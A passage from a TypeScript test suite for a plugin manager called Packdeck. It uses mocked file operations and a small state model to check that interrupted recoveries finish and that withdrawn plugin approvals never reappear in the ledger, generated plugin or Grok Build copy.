  const handlers = createPanelRequests(engine) as unknown as Record<string, (input?: unknown) => unknown>;
  handlers["packdeck.recoveryNotes"]();
  const root = path.dirname(homes.packdeck);
  const again = openEngine({ home: homes.packdeck, homes, allowRoots: [root], registerWithCli: true, runner: { run: () => success } });
  again.createProfile("Another");
  t.mock.restoreAll();
  assert.equal(fs.existsSync(pending), false);
  const said = (createPanelRequests(again) as unknown as Record<string, (input?: unknown) => unknown>)["packdeck.recoveryNotes"]() as string[];
  assert.ok(said.some((line) => /Packdeck kept .*\.plugin-kept-/.test(line)), said.join("\n"));
});

// Intent: looking at a kept place only to name it never blocks the retry ("notices without sacrificing retry"): when the listing of
// the folder an edited saved plugin was kept in is refused after the move, a fresh engine still finishes the recovery.
test("a recovery stopped after it moved an edited saved plugin aside finishes when the kept folder cannot be listed", (t) => {
  const { homes, engine, id, block, pending } = interruptedApply(t, (homes) => {
    fs.writeFileSync(path.join(homes.packdeck, "generated", "marketplace", "plugins", "pd-work", "my-note.txt"), "mine\n");
  });
  engine.denyPart(id);
  block.retire = false;
  block.history = false;
  const rename = fs.renameSync;
  const stop = { on: true };
  t.mock.method(fs, "renameSync", (from: fs.PathLike, to: fs.PathLike) => {
    rename(from, to);
    if (stop.on && /\.plugin-kept-[^\\/]+[\\/]pd-work$/.test(String(to))) throw new Error("stopped by the test");
  });
  assert.throws(() => engine.createProfile("Other"), /stopped by the test/);
  stop.on = false;
  const kept = JSON.parse(fs.readFileSync(pending, "utf8")).keptAside as string[];
  assert.ok(kept.length > 0 && fs.existsSync(path.join(kept[0]!, "pd-work", "my-note.txt")));
  const list = fs.readdirSync;
  t.mock.method(fs, "readdirSync", ((dir: fs.PathLike, ...rest: unknown[]) => {
    if (kept.includes(String(dir))) throw Object.assign(new Error("EACCES: permission denied"), { code: "EACCES" });
    return (list as (...args: unknown[]) => unknown)(dir, ...rest);
  }) as typeof fs.readdirSync);
  const again = openEngine({ home: homes.packdeck, homes, allowRoots: [path.dirname(homes.packdeck)], registerWithCli: true, runner: { run: () => success } });
  again.createProfile("Another");
  t.mock.restoreAll();
  assert.equal(fs.existsSync(pending), false, "the recovery finished");
  assert.equal(fs.readFileSync(path.join(kept[0]!, "pd-work", "my-note.txt"), "utf8"), "mine\n");
});

// Intent: "report the kept location" through a restart, whichever step the first run stopped after: the files an edited saved
// plugin left in storage, or an edited saved plugin kept beside the live folder once the saved tree is back, are named by the
// fresh engine that finishes the recovery.
const strayAside = (aside: string) => fs.writeFileSync(path.join(aside, "stray.txt"), "left by someone\n");
const afterStripCleanup = (from: string, to: string) => /\.strip$/.test(from) && /\.plugin-kept-[^\\/]+$/.test(to);
for (const [name, editedPlugin, edit, stopAt, journalEdit] of [
  ["strip cleanup moved what was left aside", false, strayAside, afterStripCleanup, undefined],
  ["strip cleanup moved what was left aside and the last step was saved as done", false, strayAside, afterStripCleanup, "no steps"],
  ["strip cleanup moved what was left aside and another recorded place cannot be read", false, strayAside, afterStripCleanup, "unreadable place"],
  ["the saved tree was put back with an edited plugin kept", true, null, (from: string, to: string, generated: string) => to === generated && /plugin-history/.test(from), undefined],
] as const) {
  test(`a recovery stopped after ${name} still names the kept place when a fresh engine finishes it`, (t) => {
    const { homes, engine, id, block, pending, generated } = interruptedApply(t, (homes) => {
      if (editedPlugin) fs.writeFileSync(path.join(homes.packdeck, "generated", "marketplace", "plugins", "pd-work", "my-note.txt"), "mine\n");
    });
    engine.denyPart(id);
    block.retire = false;
    block.history = false;
    const rename = fs.renameSync;
    const stop = { on: true };
    t.mock.method(fs, "renameSync", (from: fs.PathLike, to: fs.PathLike) => {
      rename(from, to);
      if (edit && /\.strip[\\/]pd-work$/.test(String(to))) edit(path.dirname(String(to)));
      if (stop.on && stopAt(String(from), String(to), generated)) throw new Error("stopped by the test");
    });
    assert.throws(() => engine.createProfile("Other"), /stopped by the test/);
    stop.on = false;
    const handlers = createPanelRequests(engine) as unknown as Record<string, (input?: unknown) => unknown>;
    handlers["packdeck.recoveryNotes"]();
    const refused = plainFolder("packdeck-refused-");
    t.after(() => fs.rmSync(refused, { recursive: true, force: true }));
    if (journalEdit !== undefined) {
      const held = JSON.parse(fs.readFileSync(pending, "utf8"));
      // The last save left nothing to redo and no rebuild owed: the record only waits to be removed.
      if (journalEdit === "no steps") { held.steps = []; delete held.refresh; delete held.withheld; delete held.revoked; delete held.rebound; }
      else {
        // A recorded place that holds a file but whose listing the filesystem refuses; a mode bit would not refuse on Windows or as root.
        const unreadable = path.join(refused, ".plugin-kept-0");
        fs.mkdirSync(unreadable);
        fs.writeFileSync(path.join(unreadable, "mine.txt"), "mine\n");
        held.keptAside = [unreadable, ...(held.keptAside ?? [])];
        const list = fs.readdirSync;
        t.mock.method(fs, "readdirSync", ((dir: fs.PathLike, ...rest: unknown[]) => {
          if (String(dir) === unreadable) throw Object.assign(new Error("EACCES: permission denied"), { code: "EACCES" });
          return (list as (...args: unknown[]) => unknown)(dir, ...rest);
        }) as typeof fs.readdirSync);
      }
      fs.writeFileSync(pending, JSON.stringify(held));
    }
    // Nothing the first engine said may be left to be read: the fresh engine's own recovery must say it.
    handlers["packdeck.recoveryNotes"]();
    const again = openEngine({ home: homes.packdeck, homes, allowRoots: [path.dirname(homes.packdeck)], registerWithCli: true, runner: { run: () => success } });
    again.createProfile("Another");
    t.mock.restoreAll();
    assert.equal(fs.existsSync(pending), false);
    const said = (createPanelRequests(again) as unknown as Record<string, (input?: unknown) => unknown>)["packdeck.recoveryNotes"]() as string[];
    const kept = said.map((line) => /Packdeck kept (.*\.plugin-kept-[0-9a-f-]+),/.exec(line)?.[1]).filter((place): place is string => place !== undefined);
    assert.ok(kept.length > 0, `${said.join("\n")} | ${fs.readdirSync(homes.packdeck).join(",")}`);
    assert.ok(kept.every((place) => fs.existsSync(place)), `each place named exists: ${said.join("\n")} | ${fs.readdirSync(homes.packdeck).join(",")}`);
  });
}

// Intent: History follows only a generated tree whose rebuild Packdeck checked ("derive rebound values from checked writes, not
// a rescan"): a file someone adds between the saved tree being put back and the rebuild is not adopted as what Undo expects, so
// Undo of that set refuses and leaves the file.
test("Undo refuses after a recovery when a file was added to the put-back tree before its rebuild", (t) => {
  const ctx = withRunner(t, () => {});
  const { homes, engine, notes } = ctx;
  const id = notes().id;
  engine.allowPart(id, notes().hash);
  const first = engine.plugins.apply({ operations: [{ op: "switch", id: "profile:Work", enabled: false }] });
  const generated = path.join(homes.packdeck, "generated");
  const history = path.join(homes.packdeck, "plugin-history.json");
  const rename = fs.renameSync;
  const block = { retire: true, history: true, edit: false };
  const outside = path.join(generated, "marketplace", "outside.txt");
  t.mock.method(fs, "renameSync", (from: fs.PathLike, to: fs.PathLike) => {
    if (block.history && String(to) === history) throw new Error("could not save History");
    if (block.retire && String(from) === generated && /\.discard$/.test(String(to))) throw new Error("could not put back the generated tree");
    rename(from, to);
    if (block.edit && String(to) === generated && /plugin-history/.test(String(from))) fs.writeFileSync(outside, "mine\n");
  });
  assert.throws(() => engine.plugins.apply({ operations: [{ op: "switch", id: "profile:Work", enabled: true }] }), /could not save History/);
  engine.denyPart(id);
  block.retire = false;
  block.history = false;
  block.edit = true;
  const other = plainFolder("packdeck-other-kit-");
  t.after(() => fs.rmSync(other, { recursive: true, force: true }));
  fs.cpSync(toolkit, other, { recursive: true });
  fs.rmSync(path.join(other, "skills"), { recursive: true, force: true });
  const manifest = path.join(other, ".claude-plugin", "plugin.json");
  fs.writeFileSync(manifest, JSON.stringify({ ...JSON.parse(fs.readFileSync(manifest, "utf8")), name: "otherkit" }, null, 2));
  engine.add(other);
  t.mock.restoreAll();
  assert.equal(fs.existsSync(path.join(homes.packdeck, ".plugin-write.json")), false, "the recovery finished");
  assert.equal(fs.readFileSync(outside, "utf8"), "mine\n");
  assert.throws(() => engine.plugins.undo(first.id), /changed|outside|no longer/);
  assert.equal(fs.readFileSync(outside, "utf8"), "mine\n", "the file is still there");
});

// ---- Withdrawal order: one small per-output model, and replays through the real engine ----
//
// Spec (docs/plugins.md, Recovery; the captain's choices "Rebuild before making plugins available" and "Record the withdrawal so
// it survives restart"): once a yes has been taken back, no step of a recovery makes a part reachable again, in any of the
// four places it can live, each judged on its own: the approval ledger (L), the saved tree (S), the generated plugin (G) and the
// Grok Build copy (K); and a recovery that is allowed to finish ends with the part gone from L, G and K.
//
// Model. Each place is in one of two states, with the part (P) or without it (N). Seven events, each at most twice, in any order:
// record (the withdrawal is written to the recovery journal, a boundary of its own), ledger (the approval list is rewritten
// without the yes, a second boundary that can stop or be refused after the record), strip (S loses the plugins Packdeck
// published, judged against the consent that stands, so only once the withdrawal is recorded), restore (S replaces G), rebuild
// (G is made from the consent that stands: without the part once the withdrawal is recorded, with it before), copy (K is made
// from G) and restart (a stop or refusal after which recovery runs again from its journal; the bytes of the ledger are never changed by a restart,
// and a withdrawal that was not durable is lost from the journal only, so a later rebuild reads the surviving ledger, which still
// holds the yes).
// The protocol under check gates ledger on the record, restore on a strip that saw the record and copy on a rebuild. Rebuild is
// not gated: it uses whatever consent the journal record or the ledger then shows. Checked: every
// order of up to six events over the seven, each at most twice, which holds the shortest finishing order (record, ledger,
// strip, rebuild, copy: five) and one finishing order through a restart (six), never raises a place that was N, and a finishing
// order exists for each. Orders longer than six are not explored.
type Slot = "P" | "N";
// recorded is what the journal holds; withdrawn is what the person did, which no recovery can read except through the journal or
// the ledger. The consent a rebuild uses is the journal's record or an already-cleared ledger, never the withdrawal itself.
type Model = { L: Slot; S: Slot; G: Slot; K: Slot; recorded: boolean; withdrawn: boolean; stripped: boolean; rebuilt: boolean };
const START: Model = { L: "P", S: "P", G: "N", K: "P", recorded: false, withdrawn: false, stripped: false, rebuilt: false };
const consent = (m: Model): Slot => (m.recorded || m.L === "N" ? "N" : "P");
const STEPS = ["record", "ledger", "strip", "restore", "rebuild", "copy", "restart"] as const;
type ModelStep = (typeof STEPS)[number];
type Protocol = { gated: boolean; durable: boolean };

function modelStep(m: Model, step: ModelStep, p: Protocol): Model | null {
  switch (step) {
    case "record": return { ...m, recorded: true, withdrawn: true };
    case "ledger": return p.gated && !m.recorded ? null : { ...m, L: "N" };
    case "strip": return m.recorded ? { ...m, S: "N", stripped: true } : p.gated ? { ...m, stripped: false } : { ...m, stripped: true };
    case "restore": return p.gated && !m.stripped ? null : { ...m, G: m.S };
    case "rebuild": return { ...m, G: consent(m), rebuilt: true };
    case "copy": return p.gated && !m.rebuilt ? null : { ...m, K: m.G };
    // A restart keeps what the journal and the folders hold and forgets what only the run knew: whether the saved tree was stripped
    // is read again from the tree, and the rebuild is owed again until a run does it.
    // A withdrawal the journal did not keep is forgotten by the restart while the disk keeps whatever was written to it.
    case "restart": return { ...m, stripped: m.S === "N", rebuilt: false, ...(p.durable ? {} : { recorded: false }) };
  }
}

// A place coming back matters once a yes was taken back; before that the consent stands and a rebuild is legitimate.
const rises = (m: Model, next: Model) => next.withdrawn && (["L", "G", "K"] as const).some((place) => next[place] === "P" && m[place] === "N");
const finished = (m: Model) => m.L === "N" && m.G === "N" && m.K === "N" && m.S === "N";

// Walks every order of events up to a length, each event at most twice. Returns the first order after which a place rises and
// every order that finishes.
function explore(p: Protocol, bound: number): { rise: ModelStep[] | null; finishes: ModelStep[][] } {
  const out = { rise: null as ModelStep[] | null, finishes: [] as ModelStep[][] };
  const walk = (m: Model, order: ModelStep[]) => {
    if (out.rise || order.length === bound) return;
    for (const step of STEPS) {
      if (order.filter((item) => item === step).length >= 2) continue;
      const next = modelStep(m, step, p);
      if (next === null) continue;
      if (rises(m, next)) { out.rise ??= [...order, step]; return; }
      if (finished(next)) { out.finishes.push([...order, step]); continue; }
      walk(next, [...order, step]);
    }
  };
  walk(START, []);
  return out;
}

// Replayed through the real engine below: record, restart, ledger, strip, rebuild, copy is the "recorded, ledger write owed, a fresh
// engine finishes it" replay, whose journal read at the restart is where the lost-record counterexample differs. Also: record then
// ledger refused (the two-denial and unverifiable-ledger replays), a stop and a fresh engine (the real Undo refused late, and
// Restore replays), then strip, rebuild and copy to the owned Grok folder.
test("the withdrawal order model: at six events over seven, the gated durable protocol never raises a place and finishes, also through a restart", () => {
  const found = explore({ gated: true, durable: true }, 6);
  assert.equal(found.rise, null);
  assert.equal(Math.min(...found.finishes.map((order) => order.length)), 5);
  assert.ok(found.finishes.every((order) => order.at(-1) !== "restart"), "a restart is never what finishes a recovery");
  // The restart that matters stands between the record and its ledger write: the withdrawal is owed and only the journal holds it.
  assert.ok(found.finishes.some((order) => order.indexOf("record") < order.indexOf("restart") && order.indexOf("restart") < order.indexOf("ledger")), "a finishing order restarts while the withdrawal is recorded and its ledger write is owed");
  assert.ok(found.finishes.every((order) => order.includes("record")), "no recovery finishes without the withdrawal being recorded");
});

// The breaks, each a different bug: restore without the gate brings the saved part back into G; a withdrawal that did not
// survive a restart leaves the yes in the ledger, so the next rebuild makes the generated plugin with the part.
test("the withdrawal order model: each missing guard lets a place rise", () => {
  assert.equal(explore({ gated: false, durable: true }, 6).rise?.at(-1), "restore");
  // The restart leaves the ledger bytes as they are but the journal forgets the record, so the next rebuild reads the yes that is
  // still in the ledger and makes the generated plugin with the part: record, restart, rebuild is the shortest such order. The
  // "recorded, ledger write owed" replay walks the same order with the record kept, and its rebuild is made without the part.
  const lost = explore({ gated: true, durable: false }, 6).rise;
  assert.equal(lost?.at(-1), "rebuild");
  assert.ok(lost.includes("restart") && lost.indexOf("record") < lost.indexOf("restart"), lost.join(","));
});

// The Grok Build copy a profile that stays enabled ends with: Packdeck's own rebuilt plugin, byte for byte, never an empty or
// older folder.
function assertRebuiltGrokCopy(watch: ReturnType<typeof observer>, plugin: string) {
  assert.ok(fs.existsSync(path.join(watch.folder, ".claude-plugin", "plugin.json")), "Grok Build holds a plugin");
  assert.equal(fs.existsSync(path.join(watch.folder, ".mcp.json")), false, "without the withdrawn part");
  assert.equal(writeDigest(watch.folder), writeDigest(plugin), "it is the rebuilt generated plugin");
}

// Intent: a part that comes back for one sample, even inside a call that later returns with everything gone, fails the check from
// the durable withdrawal on; a rise before the withdrawal is the refused set's own move and does not.
test("the output check fails on a transient republication after the withdrawal and ignores one before it", () => {
  const series = { ledger: [true, false, false, false], generated: [true, false, true, false], grok: [true, true, false, false] };
  assert.throws(() => assertOnlyFalls(series, ["generated"], 1), /generated only falls/);
  assert.doesNotThrow(() => assertOnlyFalls(series, ["generated"], 2));
  assert.doesNotThrow(() => assertOnlyFalls(series, ["ledger", "grok"], 1));
});

// Intent: the replays' per-yes assertion catches one yes returning while another stays reachable, which the summed series cannot see.
test("assertEachFalls fails on one yes returning behind another that stays, which the summed series passes", () => {
  const fell = { ledger: [true, false, false, false], generated: [true, true, true, false], grok: [true, false, false, false] };
  const returns = { ledger: [true, false, false, false], generated: [true, false, true, false], grok: [true, false, false, false] };
  const sum = { ledger: fell.ledger, generated: [true, true, true, false], grok: fell.grok };
  assert.doesNotThrow(() => assertOnlyFalls(sum, ["ledger", "generated", "grok"]), "the summed series only falls");
  assert.doesNotThrow(() => assertEachFalls({ each: { a: fell } } as unknown as ReturnType<typeof observer>));
  assert.throws(() => assertEachFalls({ series: sum, each: { a: fell, b: returns } } as unknown as ReturnType<typeof observer>), /yes b: generated only falls/);
});

// Intent: an output that cannot be read fails the replay instead of reading as "the part is gone"; only a missing file is absence.
test("the observer throws when an output cannot be read and reads a missing one as absent", () => {
  const root = plainFolder("pd-observer-");
  try {
    const homes = { packdeck: path.join(root, "pd"), grok: path.join(root, "grok") } as unknown as ReturnType<typeof defaultHomes>;
    const plugin = path.join(root, "plugin");
    fs.mkdirSync(homes.packdeck);
    fs.mkdirSync(plugin);
    const watch = observer(homes, plugin, ["a"]);
    watch.sample();
    assert.deepEqual({ ...watch.series, errors: undefined }, { ledger: [false], generated: [false], grok: [false], errors: undefined });
    fs.mkdirSync(path.join(plugin, ".mcp.json"));
    assert.throws(() => watch.sample(), /EISDIR/);
    // A replay that catches the product's refusal around the call that sampled must still fail on the missed observation.
    fs.rmSync(path.join(plugin, ".mcp.json"), { recursive: true });
    fs.mkdirSync(homes.grok, { recursive: true });
    const fell = observer(homes, plugin, ["a"]);
    fs.writeFileSync(path.join(plugin, ".mcp.json"), JSON.stringify({ mcpServers: {} }));
    fell.sample();
    fs.writeFileSync(path.join(plugin, ".mcp.json"), "{");
    try { fell.sample(); } catch { /* the product's refusal would be swallowed here */ }
    fs.rmSync(path.join(plugin, ".mcp.json"));
    fell.sample();
    assert.throws(() => assertNeverRises(fell.series, ["generated"]), /every sample could be taken/);
    assert.throws(() => assertEachFalls(fell), /every sample could be taken/);
  } finally { fs.rmSync(root, { recursive: true, force: true }); }
});

// servers names the server each yes covers in a plugin's .mcp.json, so a yes is observed in every output by itself and one yes
// staying reachable cannot hide another coming back. Without it every yes is read as the file existing.
function observer(homes: ReturnType<typeof defaultHomes>, plugin: string, ids: string[], servers: Record<string, string> = {}) {
  const folder = path.join(homes.grok, "plugins", "pd-work");
  const ledger = path.join(homes.packdeck, "approvals.json");
  // A failed observation is kept on every series as well as thrown: the replays call the sampler from rename hooks inside calls
  // whose product refusals they catch, and a catch must not turn a missed observation into a pass. The assertions below read it.
  const errors: unknown[] = [];
  const series = { ledger: [] as boolean[], generated: [] as boolean[], grok: [] as boolean[], errors } as { ledger: boolean[]; generated: boolean[]; grok: boolean[]; errors?: unknown[] };
  const each: Record<string, typeof series> = Object.fromEntries(ids.map((id) => [id, { ledger: [], generated: [], grok: [], errors }]));
  // Only ENOENT is absence; an unreadable or unparsable file throws, so a failed observation never reads as "the part is gone".
  const read = (file: string): string | null => {
    try { return fs.readFileSync(file, "utf8"); } catch (error) { if ((error as NodeJS.ErrnoException).code === "ENOENT") return null; throw error; }
  };
  const serversIn = (dir: string): string[] => {
    const text = read(path.join(dir, ".mcp.json"));
    return text === null ? [] : Object.keys(JSON.parse(text).mcpServers ?? {});
  };
  const sample = () => {
    try { observe(); } catch (error) { errors.push(error); throw error; }
  };
  const observe = () => {
    const text = read(ledger) ?? "";
    const has = (dir: string) => read(path.join(dir, ".mcp.json")) !== null;
    series.ledger.push(ids.some((id) => text.includes(id)));
    series.generated.push(has(plugin));
    series.grok.push(has(folder));
    const generated = serversIn(plugin);
    const grok = serversIn(folder);
    for (const id of ids) {
      each[id]!.ledger.push(text.includes(id));
      each[id]!.generated.push(servers[id] === undefined ? has(plugin) : generated.includes(servers[id]!));
      each[id]!.grok.push(servers[id] === undefined ? has(folder) : grok.includes(servers[id]!));
    }
  };
  return { series, each, sample, folder };
}

// Every yes, in each of the three outputs on its own, only falls and ends gone.
function assertEachFalls(watch: ReturnType<typeof observer>, from = 0) {
  for (const [id, series] of Object.entries(watch.each)) {
    try { assertOnlyFalls(series, ["ledger", "generated", "grok"], from); } catch (error) { throw new Error(`yes ${id}: ${(error as Error).message}`); }
  }
}

// A refusal leaves the three outputs as they were: no output ever rises, and none changes its bytes.
function assertNeverRises(series: ReturnType<typeof observer>["series"], outputs: ("ledger" | "generated" | "grok")[], from = 0) {
  assert.deepEqual(series.errors ?? [], [], "every sample could be taken");
  for (const output of outputs) {
    const seen = series[output].slice(from);
    assert.deepEqual(seen, [...seen].sort((a, b) => Number(b) - Number(a)), `${output} never rises: ${seen.join(",")}`);
  }
}

// Each output falls at most once and ends without the part, judged separately so one cannot hide another rising. Each starts
// with the part, so an output that never held it cannot pass by staying empty.
// from is the first sample after the withdrawal, for a replay whose earlier samples include the refused set's own moves.
function assertOnlyFalls(series: ReturnType<typeof observer>["series"], outputs: ("ledger" | "generated" | "grok")[], from = 0) {
  assert.deepEqual(series.errors ?? [], [], "every sample could be taken");
  for (const output of outputs) {
    assert.ok(series[output].length > 0, `${output} was observed`);
    assert.equal(series[output][0], true, `${output} held the part before the withdrawal`);
    const seen = series[output].slice(from);
    assert.deepEqual(seen, [...seen].sort((a, b) => Number(b) - Number(a)), `${output} only falls: ${seen.join(",")}`);
    assert.equal(seen.at(-1), false, `${output} ends without the part`);
  }
}

// Intent: the same schedules the model explores, replayed through the real Apply, Parts deny, a stop, a fresh engine and a retry,
// with the three outputs observed separately after every rename.
for (const stop of ["retire", "put"] as const) for (const restart of [false, true]) {
  if (restart && stop === "retire") continue;
  test(`each output separately never rises after a withdrawal: Apply recovery stopped at ${stop}${restart ? ", resumed by a fresh engine" : ""}`, (t) => {
    const ctx = interruptedApply(t, (homes, engine) => {
      fs.mkdirSync(homes.grok, { recursive: true });
      engine.off("Work");
      engine.on("Work");
    });
    const { homes, engine, plugin, id, pending, block } = ctx;
    const watch = observer(homes, plugin, [id]);
    watch.sample();
    engine.denyPart(id);
    watch.sample();
    const rename = fs.renameSync;
    t.mock.method(fs, "renameSync", (from: fs.PathLike, to: fs.PathLike) => {
      (rename as (a: fs.PathLike, b: fs.PathLike) => void)(from, to);
      watch.sample();
    });
    block.retire = false;
    block.history = false;
    let again = engine;
    if (stop === "put") {
      block.put = true;
      assert.throws(() => engine.createProfile("Other"), /stopped before the saved tree was put back/);
      block.put = false;
      if (restart) {
        fs.mkdirSync(path.join(homes.packdeck, "generated"), { recursive: true });
        again = openEngine({ home: homes.packdeck, homes, allowRoots: [path.dirname(homes.packdeck)], registerWithCli: true, runner: { run: () => success } });
      }
    }
    again.createProfile("Another");
    t.mock.restoreAll();
    assert.equal(fs.existsSync(pending), false);
    assertOnlyFalls(watch.series, ["ledger", "generated", "grok"]);
    assertRebuiltGrokCopy(watch, plugin);
  });
}

// Intent: the finishing order the model walks through a restart: the withdrawal is recorded, its ledger write is refused, a fresh
// engine starts, and its recovery writes the ledger, rebuilds and copies. The journal at the restart is what keeps the withdrawal,
// the one place the lost-record counterexample (a restart that forgets it) differs.
test("each output separately never rises after a withdrawal: recorded, ledger write owed, a fresh engine finishes it", (t) => {
  const { homes, engine, plugin, id, pending, block } = interruptedApply(t, (homes, engine) => {
    fs.mkdirSync(homes.grok, { recursive: true });
    engine.off("Work");
    engine.on("Work");
  });
  const watch = observer(homes, plugin, [id]);
  watch.sample();
  const ledger = path.join(homes.packdeck, "approvals.json");
  const rename = fs.renameSync;
  const refuse = { ledger: true };
  t.mock.method(fs, "renameSync", (from: fs.PathLike, to: fs.PathLike) => {
    if (refuse.ledger && String(to) === ledger) throw new Error("could not write approvals.json");
    (rename as (a: fs.PathLike, b: fs.PathLike) => void)(from, to);
    watch.sample();
  });
  try { engine.denyPart(id); } catch { /* the ledger write is refused; the withdrawal is recorded first */ }
  watch.sample();
  const held = JSON.parse(fs.readFileSync(pending, "utf8"));
  const owed = [held.revoked?.ids, ...held.steps.map((step: { withdrawn?: string[] }) => step.withdrawn)].flat().filter(Boolean);
  assert.ok(owed.includes(id), "the journal holds the withdrawal");
  assert.ok(fs.readFileSync(ledger, "utf8").includes(id), "the ledger write is still owed");
  refuse.ledger = false;
  block.retire = false;
  block.history = false;
  // A first fresh engine stops before the saved tree is put back, so the withdrawal must survive a second restart as well.
  block.put = true;
  const first = openEngine({ home: homes.packdeck, homes, allowRoots: [path.dirname(homes.packdeck)], registerWithCli: true, runner: { run: () => success } });
  assert.throws(() => first.createProfile("Other"), /stopped before the saved tree was put back/);
  watch.sample();
  block.put = false;
  fs.mkdirSync(path.join(homes.packdeck, "generated"), { recursive: true });
  const again = openEngine({ home: homes.packdeck, homes, allowRoots: [path.dirname(homes.packdeck)], registerWithCli: true, runner: { run: () => success } });
  again.createProfile("Another");
  watch.sample();
  t.mock.restoreAll();
  assert.equal(fs.existsSync(pending), false, "the recovery finished");
  assertOnlyFalls(watch.series, ["ledger", "generated", "grok"]);
  assertRebuiltGrokCopy(watch, plugin);
});

// Intent: the same rule through a real Undo whose History write refuses late, then a Parts deny, a fresh engine and a retry.
test("each output separately never rises after a withdrawal: a real Undo refused late, then recovered by a fresh engine", (t) => {
  const { homes, engine, plugin, notes } = withRunner(t, () => {});
  fs.mkdirSync(homes.grok, { recursive: true });
  const id = notes().id;
  engine.allowPart(id, notes().hash);
  engine.off("Work");
  engine.on("Work");
  engine.plugins.apply({ operations: [{ op: "switch", id: "profile:Work", enabled: false }] });
  const second = engine.plugins.apply({ operations: [{ op: "switch", id: "profile:Work", enabled: true }] });
  const history = path.join(homes.packdeck, "plugin-history.json");
  const pending = path.join(homes.packdeck, ".plugin-write.json");
  const watch = observer(homes, plugin, [id]);
  watch.sample();
  const rename = fs.renameSync;
  const generated = path.join(homes.packdeck, "generated");
  const block = { history: true, retire: true };
  let withdrawnAt: number | undefined;
  t.mock.method(fs, "renameSync", (from: fs.PathLike, to: fs.PathLike) => {
    if (block.history && String(to) === history) throw new Error("could not save History");
    if (block.retire && String(from) === generated && /plugin-history|\.discard$/.test(String(to))) throw new Error("could not put back the generated tree");
    (rename as (a: fs.PathLike, b: fs.PathLike) => void)(from, to);
    // The withdrawal counts from the journal save that makes it durable, inside the deny, not from where the call returns.
    if (withdrawnAt === undefined && String(to) === pending) {
      const held = JSON.parse(fs.readFileSync(pending, "utf8")) as { steps: { withdrawn?: unknown }[]; revoked?: unknown };
      if (held.revoked !== undefined || held.steps.some((step) => step.withdrawn !== undefined)) withdrawnAt = watch.series.ledger.length;
    }
    watch.sample();
  });
  assert.throws(() => engine.plugins.undo(second.id), /could not save History|recovery/);
  watch.sample();
  assert.ok(fs.existsSync(pending), "the refused Undo left its recovery pending");
  try { engine.denyPart(id); } catch { /* recovery stops at the blocked move; the withdrawal is recorded */ }
  watch.sample();
  assert.notEqual(withdrawnAt, undefined, "the journal held the withdrawal");
  assert.throws(() => engine.createProfile("Probe"), /could not put back the generated tree|recovery/);
  watch.sample();
  block.history = false;
  block.retire = false;
  watch.sample();
  const again = openEngine({ home: homes.packdeck, homes, allowRoots: [path.dirname(homes.packdeck)], registerWithCli: true, runner: { run: () => success } });
  // A write that leaves profiles alone finishes the recovery, so the refused set is still the newest.
  const other = plainFolder("packdeck-other-kit-");
  t.after(() => fs.rmSync(other, { recursive: true, force: true }));
  fs.cpSync(toolkit, other, { recursive: true });
  fs.rmSync(path.join(other, "skills"), { recursive: true, force: true });
  const manifest = path.join(other, ".claude-plugin", "plugin.json");
  fs.writeFileSync(manifest, JSON.stringify({ ...JSON.parse(fs.readFileSync(manifest, "utf8")), name: "otherkit" }, null, 2));
  again.add(other);
  t.mock.restoreAll();
  assert.equal(fs.existsSync(pending), false, "the recovery finished");
  assertOnlyFalls(watch.series, ["ledger", "generated", "grok"], withdrawnAt!);
  // The set the refused Undo was reverting left the profile enabled, so Grok Build ends with the rebuilt plugin.
  assertRebuiltGrokCopy(watch, plugin);
  // The History entry the refused Undo left is still usable: the retry reverts that same set with its owned Grok copy.
  assert.equal(again.plugins.undo(second.id).id, second.id);
});

// Intent: History follows the saved copy a refused Undo returned only while it is the tree and folder checked before the move
// ("derive rebound values from checked writes, not a rescan"): a stop after the return rename, then a file added to the returned
// copy, leaves History without that copy, so Undo of the set refuses and the added file stays.
for (const edit of [false, true]) {
  test(`a returned Undo copy ${edit ? "that gained a file after the stop is not adopted by History" : "left as it was is adopted by History"}`, (t) => {
    const { homes, engine, plugin, notes } = withRunner(t, () => {});
    fs.mkdirSync(homes.grok, { recursive: true });
    const id = notes().id;
    engine.allowPart(id, notes().hash);
    engine.off("Work");
    engine.on("Work");
    engine.plugins.apply({ operations: [{ op: "switch", id: "profile:Work", enabled: false }] });
    const second = engine.plugins.apply({ operations: [{ op: "switch", id: "profile:Work", enabled: true }] });
    const history = path.join(homes.packdeck, "plugin-history.json");
    const pending = path.join(homes.packdeck, ".plugin-write.json");
    const generated = path.join(homes.packdeck, "generated");
    const rename = fs.renameSync;
    const block = { history: true, retire: true, stop: false };
    t.mock.method(fs, "renameSync", (from: fs.PathLike, to: fs.PathLike) => {
      if (block.history && String(to) === history) throw new Error("could not save History");
      if (block.retire && String(from) === generated && /plugin-history|\.discard$/.test(String(to))) throw new Error("could not put back the generated tree");
      (rename as (a: fs.PathLike, b: fs.PathLike) => void)(from, to);
      watch.sample();
      if (block.stop && String(from) === generated && /plugin-history/.test(String(to))) throw new Error("stopped after the saved copy was returned");
    });
    const watch = observer(homes, plugin, [id], { [id]: "notes" });
    watch.sample();
    assert.throws(() => engine.plugins.undo(second.id), /could not save History|recovery/);
    // The refused Undo's own moves come before the withdrawal; every sample from the deny on is judged.
    const withdrawnAt = watch.series.ledger.length;
    try { engine.denyPart(id); } catch { /* recovery stops at the blocked move; the withdrawal is recorded */ }
    watch.sample();
    // The first recovery run is refused before it moves the copy; the next moves it back and stops right after the rename.
    assert.throws(() => engine.createProfile("Probe"), /could not put back the generated tree|recovery/);
    block.retire = false;
    block.stop = true;
    assert.throws(() => engine.createProfile("Again"), /stopped after the saved copy was returned/);
    block.stop = false;
    const journal = JSON.parse(fs.readFileSync(pending, "utf8"));
    const returned = journal.returned?.[0]?.returnTo as string | undefined;
    assert.ok(returned && fs.existsSync(returned), "the saved copy is back in History's folder");
    const added = path.join(returned, "marketplace", "added-after-stop.txt");
    if (edit) fs.writeFileSync(added, "mine\n");
    block.history = false;
    const again = openEngine({ home: homes.packdeck, homes, allowRoots: [path.dirname(homes.packdeck)], registerWithCli: true, runner: { run: () => success } });
    const other = plainFolder("packdeck-other-kit-");
    t.after(() => fs.rmSync(other, { recursive: true, force: true }));
    fs.cpSync(toolkit, other, { recursive: true });
    fs.rmSync(path.join(other, "skills"), { recursive: true, force: true });
    const manifest = path.join(other, ".claude-plugin", "plugin.json");
    fs.writeFileSync(manifest, JSON.stringify({ ...JSON.parse(fs.readFileSync(manifest, "utf8")), name: "otherkit" }, null, 2));
    again.add(other);
    t.mock.restoreAll();
    assert.equal(fs.existsSync(pending), false, "the recovery finished");
    watch.sample();
    // Whether or not the returned copy is adopted, no output has the withdrawn part again once the deny made it durable.
